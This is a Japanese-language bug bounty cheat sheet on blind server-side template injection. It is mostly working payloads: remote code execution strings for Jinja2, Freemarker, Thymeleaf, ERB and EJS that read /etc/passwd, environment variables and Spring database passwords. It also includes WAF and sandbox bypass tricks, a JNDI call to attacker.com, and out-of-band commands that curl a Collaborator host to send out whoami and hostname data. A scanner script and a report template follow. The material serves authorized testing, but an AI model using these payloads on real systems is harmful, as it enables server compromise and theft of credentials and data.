# Blind SSTI (Server-Side Template Injection) Attack Patterns

> PortSwigger Top 10 Web Hacking Techniques 2025: #1
> Bug Bounty Range: $3,000 - $25,000+

## Overview

Server-Side Template Injection (SSTI) は、ユーザー入力がテンプレートエンジンの式として評価される脆弱性。Error-based Blind SSTI は、出力が直接見えない場合でも、エラーメッセージの差異、タイミング差異、OOB (Out-of-Band) 通信を利用してデータを抽出する手法。

---

## 1. テンプレートエンジン特定フロー

### 判定ツリー図
```
${7*7}
├── 49 → Java系の可能性
│   ├── ${7*'7'} → 7777777 → Jinja2
│   ├── ${7*'7'} → 49 → Twig or Unknown
│   └── #{7*7} → 49 → Thymeleaf / EL
│
├── ${7*7} (そのまま) → ${} は未処理
│   ├── {{7*7}} → 49 → Jinja2 / Twig / Handlebars / Nunjucks
│   │   ├── {{7*'7'}} → 7777777 → Jinja2 / Nunjucks
│   │   ├── {{7*'7'}} → 49 → Twig
│   │   └── {{7*'7'}} → エラー → Handlebars
│   │
│   ├── {{7*7}} (そのまま) → {{}} は未処理
│   │   ├── <%= 7*7 %> → 49 → ERB / EJS
│   │   ├── #{7*7} → 49 → Pug (Jade) / Slim
│   │   └── {7*7} → 49 → Velocity / Smarty
│   │
│   └── {{7*7}} → エラー → テンプレートエンジンは存在するがエラー
│
└── エラー → ${} でエラー → テンプレートエンジンが処理を試みた
    → エラーメッセージからエンジン特定
```

### ポリグロット検出ペイロード
```
# 複数のテンプレートエンジンで異なる反応を引き起こすペイロード
${{<%[%'"}}%\

# 各エンジンの反応:
# Jinja2: TemplateError ({{ の処理でエラー)
# Twig: Parse error
# Freemarker: ParseException
# Thymeleaf: TemplateProcessingException
# ERB: SyntaxError
# Smarty: Smarty Compiler Error
# 非テンプレート: そのまま出力
```

### 段階的特定ペイロード
```bash
# Step 1: テンプレートエンジンの存在確認
payloads_step1=(
  '${7*7}'
  '{{7*7}}'
  '#{7*7}'
  '<%= 7*7 %>'
  '{7*7}'
  '{{= 7*7}}'
  '#set($x=7*7)${x}'
)

# Step 2: エンジンの特定
payloads_step2=(
  # Jinja2 特定
  '{{config}}'
  '{{self.__class__}}'
  # Twig 特定
  '{{_self.env.getExtensions()}}'
  # Freemarker 特定
  '${.version}'
  '${.now}'
  # Thymeleaf 特定
  '${#dates.createNow()}'
  # Smarty 特定
  '{$smarty.version}'
  # Velocity 特定
  '#set($x="test")$x'
  # ERB 特定
  '<%= Rails.version %>'
  # Handlebars 特定
  '{{#with "test"}}{{.}}{{/with}}'
  # Pug 特定
  '#{process.env}'
)

TARGET="https://target.com/api/template"
for payload in "${payloads_step1[@]}"; do
  echo "Testing: $payload"
  curl -s "$TARGET" -d "input=$payload" | head -5
  echo "---"
done
```

---

## 2. Error-based データ抽出

### Jinja2 (Python)

#### 基本ペイロード
```python
# RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# __class__ チェーン (サンドボックスバイパス)
{{''.__class__.__mro__[2].__subclasses__()}}
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}

# request オブジェクト経由
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__init__.__globals__['current_app'].config}}

# lipsum trick
{{lipsum.__globals__['os'].popen('id').read()}}

# cycler trick
{{cycler.__init__.__globals__.os.popen('id').read()}}

# joiner trick
{{joiner.__init__.__globals__.os.popen('id').read()}}

# namespace trick
{{namespace.__init__.__globals__.os.popen('id').read()}}
```

#### Error-based 抽出
```python
# エラーメッセージに情報を含ませる
{{1/0}}
# → ZeroDivisionError: division by zero (テンプレートエンジンの存在確認)

# 存在しない属性アクセスでエラーメッセージに変数情報を含ませる
{{config.NONEXISTENT_KEY}}
# → UndefinedError: 'dict object' has no attribute 'NONEXISTENT_KEY'

# 意図的な型エラー
{{'a' + 1}}
# → TypeError: can only concatenate str (not "int") to str

# エラーメッセージに環境変数を埋め込む
{{().__class__.__bases__[0].__subclasses__()[X].__init__.__globals__['os'].environ}}
```

### Freemarker (Java)

#### 基本ペイロード
```java
// RCE
${"freemarker.template.utility.Execute"?new()("id")}

// ObjectConstructor
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder", ["id"]).start()}

// JndiObjectFactory (JNDI injection)
${"freemarker.template.utility.JndiObjectFactory"?new()("ldap://attacker.com/exploit")}

// 環境変数の読み取り
${.data_model}
${.globals}
${.vars}

// ファイル読み取り
<#assign f = "freemarker.template.utility.Execute"?new()>
${f("cat /etc/passwd")}
```

#### Error-based 抽出
```java
// 型エラーでデータ漏洩
${"freemarker.template.utility.Execute"?new()("id") + 0}
// → エラーメッセージにコマンド実行結果が含まれる場合あり

// 存在しない変数へのアクセス
${nonExistentVar}
// → エラーメッセージにテンプレートの情報が含まれる

// バージョン情報
${.version}
```

### Thymeleaf (Java/Spring)

#### 基本ペイロード
```java
// SpEL インジェクション
${T(java.lang.Runtime).getRuntime().exec('id')}

// ProcessBuilder
${new java.lang.ProcessBuilder({'id'}).start()}

// Spring 固有
${#ctx.getEnvironment().getProperty('spring.datasource.password')}

// ファイル読み取り
${T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('/etc/passwd'))}

// URL パスベースの SSTI (Thymeleaf 特有)
// /path/{payload} がテンプレート名として解釈される場合
GET /doc/__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x HTTP/1.1

// 前処理式
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
```

#### Error-based 抽出
```java
// 意図的なエラーでスタックトレースに情報を含ませる
${T(java.lang.Integer).parseInt('not_a_number')}
// → NumberFormatException のスタックトレース

// null 参照エラー
${#strings.toString(null.class)}
// → NullPointerException
```

### ERB (Ruby)

#### 基本ペイロード
```ruby
# RCE
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read() %>
<%= Kernel.exec('id') %>

# ファイル読み取り
<%= File.read('/etc/passwd') %>

# 環境変数
<%= ENV.to_a %>
```

### EJS (Node.js)

#### 基本ペイロード
```javascript
// RCE
<%= process.mainModule.require('child_process').execSync('id').toString() %>

// 環境変数
<%= JSON.stringify(process.env) %>

// ファイル読み取り
<%= require('fs').readFileSync('/etc/passwd', 'utf8') %>
```

---

## 3. Blind SSTI の検出

### 3.1 時間ベース (Time-based)

```python
# Jinja2 - 重いループ
{% for i in range(100000000) %}{% endfor %}

# Jinja2 - sleep (OS経由)
{{config.__class__.__init__.__globals__['os'].popen('sleep 5').read()}}

# Freemarker - sleep
${"freemarker.template.utility.Execute"?new()("sleep 5")}

# Thymeleaf - sleep
${T(java.lang.Thread).sleep(5000)}

# ERB - sleep
<%= sleep(5) %>

# EJS - sleep (同期的に)
<%= require('child_process').execSync('sleep 5') %>
```

### テスト手順
```bash
#!/bin/bash
TARGET="https://target.com/api/render"
PARAM="template"

# 各エンジンのsleepペイロードをテスト
declare -A sleep_payloads
sleep_payloads[jinja2]='{% for i in range(10000000) %}a{% endfor %}'
sleep_payloads[freemarker]='${"freemarker.template.utility.Execute"?new()("sleep 5")}'
sleep_payloads[thymeleaf]='${T(java.lang.Thread).sleep(5000)}'
sleep_payloads[erb]='<%= sleep(5) %>'

for engine in "${!sleep_payloads[@]}"; do
  payload="${sleep_payloads[$engine]}"
  echo "Testing $engine..."

  # ベースライン測定
  baseline=$(curl -s -o /dev/null -w "%{time_total}" "$TARGET" -d "${PARAM}=test")

  # ペイロード測定
  timing=$(curl -s -o /dev/null -w "%{time_total}" "$TARGET" \
    --data-urlencode "${PARAM}=${payload}")

  echo "  Baseline: ${baseline}s, Payload: ${timing}s"

  # 5秒以上の差異がある場合、SSTI の可能性
  diff=$(python3 -c "print(float('$timing') - float('$baseline'))")
  if python3 -c "exit(0 if float('$diff') > 4.0 else 1)"; then
    echo "  [VULNERABLE] $engine SSTI detected! (${diff}s delay)"
  fi
done
```

### 3.2 OOB (Out-of-Band) 検出

```python
# Jinja2 - DNS/HTTP コールバック
{{config.__class__.__init__.__globals__['os'].popen('curl https://BURP_COLLABORATOR_ID.oastify.com').read()}}
{{config.__class__.__init__.__globals__['os'].popen('nslookup BURP_COLLABORATOR_ID.oastify.com').read()}}

# Freemarker - DNS/HTTP コールバック
${"freemarker.template.utility.Execute"?new()("curl https://BURP_COLLABORATOR_ID.oastify.com")}
${"freemarker.template.utility.Execute"?new()("nslookup BURP_COLLABORATOR_ID.oastify.com")}

# Thymeleaf - DNS/HTTP コールバック
${T(java.lang.Runtime).getRuntime().exec('curl https://BURP_COLLABORATOR_ID.oastify.com')}

# ERB - DNS/HTTP コールバック
<%= `curl https://BURP_COLLABORATOR_ID.oastify.com` %>

# EJS - DNS/HTTP コールバック
<%= require('child_process').execSync('curl https://BURP_COLLABORATOR_ID.oastify.com') %>
```

### OOB でのデータ抽出
```python
# DNS経由でデータを抽出（1ラベル63文字制限に注意）
# Jinja2
{{config.__class__.__init__.__globals__['os'].popen('curl https://$(whoami).BURP_COLLABORATOR_ID.oastify.com').read()}}

# コマンド結果をBase64エンコードしてDNSで送信
{{config.__class__.__init__.__globals__['os'].popen('curl https://$(cat /etc/hostname | base64 | tr -d "\\n").BURP_COLLABORATOR_ID.oastify.com').read()}}
```

### 3.3 エラーメッセージの差異分析

```bash
# 有効なテンプレート式 vs 無効な式で異なるエラーが返るかテスト
TARGET="https://target.com/api/render"

# ケース1: 通常の文字列 → 正常レスポンス
curl -s "$TARGET" -d "input=hello"

# ケース2: 無効なテンプレート構文 → テンプレートエラー（エンジン存在の証拠）
curl -s "$TARGET" -d "input={{invalid syntax here"

# ケース3: 有効な式 → 評価結果またはエラー
curl -s "$TARGET" -d "input={{7*7}}"

# ケース4: 存在しない変数 → 変数未定義エラー（情報漏洩の可能性）
curl -s "$TARGET" -d "input={{nonexistent_var}}"

# レスポンスの差異を比較
echo "=== Comparing responses ==="
diff <(curl -s "$TARGET" -d "input=hello") \
     <(curl -s "$TARGET" -d "input={{7*7}}")
```

---

## 4. WAF バイパステクニック

### Jinja2 WAF バイパス

```python
# {{}} がブロックされる場合
{% print(7*7) %}
{% if 1 %}49{% endif %}

# . (ドット) がブロックされる場合
{{config['SECRET_KEY']}}
{{config|attr('SECRET_KEY')}}

# _ (アンダースコア) がブロックされる場合
{{config['\x5f\x5fclass\x5f\x5f']}}
{{''|attr('\x5f\x5fclass\x5f\x5f')}}
{{request|attr('application')|attr('\x5f\x5fself\x5f\x5f')}}

# 文字列リテラルがブロックされる場合
{% set c = 'c' %}{% set o = 'o' %}{% set n = 'n' %}{% set f = 'f' %}
{% set i = 'i' %}{% set g = 'g' %}
{{(c~o~n~f~i~g)|attr('SECRET_KEY')}}

# |join フィルタを使用
{{['c','o','n','f','i','g']|join}}
{{dict(c=1,o=1,n=1,f=1,i=1,g=1)|join}}

# request.args を使用（クエリパラメータ経由で値を渡す）
# URL: /render?class=__class__&mro=__mro__
{{''|attr(request.args.class)|attr(request.args.mro)}}

# chr() を使用
{% set chr = ().__class__.__bases__[0].__subclasses__()[X].__init__.__globals__.__builtins__.chr %}
{{chr(95)~chr(95)~chr(99)~chr(108)~chr(97)~chr(115)~chr(115)~chr(95)~chr(95)}}

# lipsum を使用（__globals__ アクセス）
{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')}}

# format_spec trick
{{'{0.__class__.__mro__[2].__subclasses__}'.format('')}}
```

### Freemarker WAF バイパス
```java
// assign を使用
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

// 文字列連結
${"free"+"marker.template.utility.Execute"?new()("id")}

// new_builtin_class_resolver の回避
${object?api.class.forName("java.lang.Runtime").getMethod("exec","".class).invoke(object?api.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
```

### Thymeleaf WAF バイパス
```java
// 前処理式
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x

// URL式内
@{__${T(java.lang.Runtime).getRuntime().exec('id')}__}

// Fragment式
~{::__${T(java.lang.Runtime).getRuntime().exec('id')}__}

// 文字列連結による回避
${T(String).valueOf(T(Character).toChars(106))}  // 'j'
```

---

## 5. SSTI 検出自動化スクリプト

```python
#!/usr/bin/env python3
"""
Blind SSTI Detection Tool
Tests multiple template engines with various detection methods
"""
import requests
import time
import sys
import urllib.parse

class SSTIDetector:
    def __init__(self, target_url, param_name, method='POST'):
        self.target_url = target_url
        self.param_name = param_name
        self.method = method
        self.session = requests.Session()
        self.collaborator = "YOUR_COLLABORATOR_ID.oastify.com"

    def send_payload(self, payload, timeout=10):
        """Send payload and return response + timing"""
        start = time.time()
        try:
            if self.method == 'POST':
                resp = self.session.post(
                    self.target_url,
                    data={self.param_name: payload},
                    timeout=timeout
                )
            else:
                resp = self.session.get(
                    self.target_url,
                    params={self.param_name: payload},
                    timeout=timeout
                )
            elapsed = time.time() - start
            return resp.status_code, resp.text, elapsed
        except requests.Timeout:
            return None, None, time.time() - start
        except Exception as e:
            return None, str(e), time.time() - start

    def detect_reflection(self):
        """Phase 1: Check if template expressions are evaluated"""
        print("[*] Phase 1: Reflection detection")

        tests = [
            ("${7*7}", "49", "Dollar-brace"),
            ("{{7*7}}", "49", "Double-brace"),
            ("#{7*7}", "49", "Hash-brace"),
            ("<%= 7*7 %>", "49", "ERB-style"),
            ("{7*7}", "49", "Single-brace"),
            ("${7*7}", "49", "EL-style"),
            ("{{= 7*7}}", "49", "Mustache-eval"),
        ]

        for payload, expected, name in tests:
            status, body, elapsed = self.send_payload(payload)
            if body and expected in body:
                print(f"  [+] {name}: REFLECTED! ({payload} → {expected} found in response)")
                return name, payload
            elif body and "error" in body.lower():
                print(f"  [?] {name}: Error response (possible blind SSTI)")

        print("  [-] No direct reflection detected")
        return None, None

    def detect_error_based(self):
        """Phase 2: Error-based detection"""
        print("[*] Phase 2: Error-based detection")

        # Polyglot payload
        polyglot = "${{<%[%'\"}}%\\"
        status, body, elapsed = self.send_payload(polyglot)

        error_signatures = {
            'jinja2': ['jinja2', 'TemplateSyntaxError', 'UndefinedError'],
            'twig': ['Twig_Error', 'Twig\\Error'],
            'freemarker': ['FreeMarker', 'ParseException', 'freemarker'],
            'thymeleaf': ['TemplateProcessingException', 'thymeleaf'],
            'smarty': ['Smarty Compiler', 'smarty'],
            'erb': ['SyntaxError', 'erb'],
            'pug': ['PugError', 'pug'],
            'velocity': ['VelocityException', 'velocity'],
        }

        if body:
            for engine, signatures in error_signatures.items():
                for sig in signatures:
                    if sig.lower() in body.lower():
                        print(f"  [+] Error signature matched: {engine} ({sig})")
                        return engine

        print("  [-] No error signatures detected")
        return None

    def detect_time_based(self):
        """Phase 3: Time-based blind detection"""
        print("[*] Phase 3: Time-based blind detection")

        # Get baseline
        _, _, baseline = self.send_payload("test_baseline")
        print(f"  Baseline: {baseline:.2f}s")

        time_payloads = {
            'jinja2': '{% for i in range(10000000) %}a{% endfor %}',
            'thymeleaf': '${T(java.lang.Thread).sleep(5000)}',
            'freemarker': '${"freemarker.template.utility.Execute"?new()("sleep 5")}',
            'erb': '<%= sleep(5) %>',
        }

        for engine, payload in time_payloads.items():
            _, _, elapsed = self.send_payload(payload, timeout=15)
            diff = elapsed - baseline
            print(f"  {engine}: {elapsed:.2f}s (diff: {diff:.2f}s)")
            if diff > 4.0:
                print(f"  [+] Time-based SSTI detected: {engine}")
                return engine

        print("  [-] No time-based SSTI detected")
        return None

    def identify_engine(self):
        """Phase 4: Precise engine identification"""
        print("[*] Phase 4: Engine identification")

        identification_tests = [
            # (payload, expected_in_response, engine_name)
            ("{{config}}", "<Config", "jinja2"),
            ("{{self.__class__}}", "Template", "jinja2"),
            ("${.version}", "2.", "freemarker"),
            ("${.now}", "20", "freemarker"),
            ("{$smarty.version}", "3.", "smarty"),
            ("{{_self.env.getExtensions()}}", "array", "twig"),
        ]

        for payload, expected, engine in identification_tests:
            status, body, _ = self.send_payload(payload)
            if body and expected.lower() in body.lower():
                print(f"  [+] Identified: {engine} (payload: {payload})")
                return engine

        return None

    def run(self):
        """Run full detection suite"""
        print(f"Target: {self.target_url}")
        print(f"Parameter: {self.param_name}")
        print("=" * 60)

        # Phase 1
        engine_type, payload = self.detect_reflection()
        if engine_type:
            result = self.identify_engine()
            if result:
                return result

        # Phase 2
        engine = self.detect_error_based()
        if engine:
            return engine

        # Phase 3
        engine = self.detect_time_based()
        if engine:
            return engine

        print("\n[-] No SSTI vulnerability detected")
        return None

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <target_url> <param_name> [method]")
        print(f"Example: {sys.argv[0]} https://target.com/render template POST")
        sys.exit(1)

    target = sys.argv[1]
    param = sys.argv[2]
    method = sys.argv[3] if len(sys.argv) > 3 else 'POST'

    detector = SSTIDetector(target, param, method)
    result = detector.run()

    if result:
        print(f"\n[+] SSTI DETECTED: Template engine = {result}")
```

---

## 6. 検出チェックリスト

```
[ ] ユーザー入力が反映される全エンドポイントを列挙
[ ] ポリグロットペイロードで初期テスト
[ ] 判定ツリーに従いエンジンを特定
[ ] Blind SSTI テスト（時間ベース、OOB）
[ ] エラーメッセージの差異分析
[ ] WAFが存在する場合、バイパスペイロードを使用
[ ] RCE可能な場合、影響を確認（環境変数、ファイル読み取り等）
[ ] サンドボックスが存在する場合、バイパスを試行
```

---

## Bug Bounty レポートテンプレート

```
Title: [Blind] Server-Side Template Injection via [parameter] on [endpoint]

Severity: Critical (CVSS 9.8 if RCE, 7.5 if information disclosure only)

Description:
The parameter [param] on [URL] is processed by a [engine name] template engine.
User-supplied input is directly interpolated into the template without sanitization,
allowing an attacker to execute arbitrary [code/commands] on the server.

Template Engine: [Jinja2 / Freemarker / Thymeleaf / ERB / etc.]
Detection Method: [Reflection / Error-based / Time-based / OOB]

Steps to Reproduce:
1. Send the following request:
   [HTTP request with payload]
2. Observe [reflection of "49" / timing delay / OOB callback / error message]
3. Escalate to RCE with:
   [RCE payload]

Impact:
- Remote Code Execution on the server
- Full server compromise
- Access to internal network
- Data exfiltration

Remediation:
- Never pass user input directly to template engines
- Use sandboxed template environments
- Implement input validation and output encoding
- Use logic-less template engines (Mustache, Handlebars) for user-facing templates

Bounty Range: $3,000 - $25,000+
```
